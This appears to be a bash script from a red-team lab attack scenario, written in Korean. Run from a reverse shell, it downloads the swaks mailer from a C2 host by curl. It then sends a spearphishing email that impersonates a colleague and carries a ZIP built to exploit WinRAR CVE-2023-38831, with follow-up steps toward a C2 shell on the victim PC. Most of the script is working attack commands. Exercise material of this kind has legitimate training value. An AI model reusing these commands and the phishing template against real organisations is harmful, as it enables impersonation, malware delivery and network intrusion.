#!/bin/bash
# ============================================================
# 2단계 — 피싱 메일 발송 (A2-03)
# ============================================================
# 웹 EC2 리버스셸에서 실행 (1단계 셸 유지 중이어야 함)
# 경로: 웹 EC2 → OPT_WG G3-1 → SKY-DC01 hMailServer:25
#
# ※ 이 스크립트는 Kali에서 직접 실행하지 않음.
#    1단계 셸(웹 EC2)에서 swaks 명령을 실행한다.
#    아래는 셸에 붙여넣을 명령 생성용.
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../common/targets.env"

ZIP_PATH="$SCRIPT_DIR/build/2026년 12월 결산 제출 패키지.zip"

if [ ! -f "$ZIP_PATH" ]; then
  echo "[!] ZIP 미생성. 먼저 01-build-cve-2023-38831.py 를 실행하세요."
  exit 1
fi

echo "=============================================="
echo " 2단계: 피싱 메일 발송 준비"
echo "=============================================="
echo ""
echo " 발신: $PHISHING_FROM (이준호 사칭)"
echo " 수신: $PHISHING_TO (강현우 EMP-014)"
echo " SMTP: $HMAIL_IP:$HMAIL_PORT (hMailServer)"
echo ""
echo "── 사전 준비 ──────────────────────────────────"
echo " 1. ZIP을 웹 EC2에 전송 (1단계 셸에서):"
echo "    # 방법 1: base64 인코딩 전송"
echo "    base64 -w0 < '$ZIP_PATH' | 클립보드 복사"
echo "    # 웹 EC2 셸에서:"
echo "    echo '<붙여넣기>' | base64 -d > /tmp/phishing.zip"
echo ""
echo "    # 방법 2: python HTTP 서버"
echo "    # Kali: python3 -m http.server 9999"
echo "    # 웹 EC2: curl -o /tmp/phishing.zip http://10.30.10.20:9999/phishing.zip"
echo "    #   (C2 EC2 터널 필요: ssh -R 9999:127.0.0.1:9999)"
echo ""
echo "── 웹 EC2 셸에서 실행할 명령 ────────────────"
echo ""
cat <<'CMD'
# swaks 반입 — C2 HTTP에서 다운로드 (T1105 Ingress Tool Transfer)
# Kali 사전 준비: cp /usr/bin/swaks ~/c2-http/swaks
# C2 EC2 터널: ssh -R 8888:127.0.0.1:8888 ubuntu@$C2_EC2_EIP
curl -s http://10.30.10.20:8888/swaks -o /tmp/swaks
chmod +x /tmp/swaks

# 메일 발송 (D-36: 웹 EC2 → hMailServer)
/tmp/swaks \
  --to kang.hw@skylogis.co \
  --from "이준호 <lee.jh@skylogis.co>" \
  --server 10.20.30.10 \
  --port 25 \
  --header "Subject: [긴급] 하늘그룹 재무팀 결산 누락분 요청" \
  --body "안녕하세요, 물류운영팀 이준호입니다.
하늘그룹(finance@skygroup.co) 재무팀에서 결산 누락분을 긴급 요청했습니다.
첨부 패키지를 확인하시고 오늘 중으로 회신 부탁드립니다.

이준호 드림" \
  --attach /tmp/phishing.zip \
  --attach-name "2026년 12월 결산 제출 패키지.zip"
CMD

echo ""
echo "── 발송 후 ──────────────────────────────────"
echo " 1. hMailServer SMTP 로그에 발송 기록 확인"
echo " 2. SKY-PC01에서 사용자 역할 팀원이 Thunderbird 열기"
echo " 3. 메일 열기 → 첨부 저장 → WinRAR로 열기 → 미끼 더블클릭"
echo " 4. 02-c2-listener.sh 에서 셸 연결 확인"
